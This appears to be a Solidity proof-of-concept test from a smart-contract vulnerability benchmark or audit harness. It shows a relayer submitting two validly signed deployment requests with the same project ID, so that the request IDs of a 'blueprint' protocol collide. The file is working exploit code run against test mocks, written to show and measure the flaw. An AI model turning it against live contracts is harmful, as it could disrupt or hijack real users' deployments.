// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = keccak256("collision-project");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://server1.example";
        string memory url2 = "https://server2.example";

        bytes memory sig1 = _sign(pk, pid, proposal, url1);
        bytes memory sig2 = _sign(pk, pid, proposal, url2);

        vm.startPrank(relayer);
        (bool ok1, bytes memory ret1) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)",
                pid,
                proposal,
                url1,
                sig1
            )
        );
        require(ok1, "first WithSig request failed");
        bytes32 req1 = abi.decode(ret1, (bytes32));

        (bool ok2, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)",
                pid,
                proposal,
                url2,
                sig2
            )
        );
        vm.stopPrank();

        assertTrue(ok2, "second WithSig request reverted; no collision");
        assertEq(blueprint.getLatestDeploymentRequestID(signer), req1, "requestID did not collide");
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
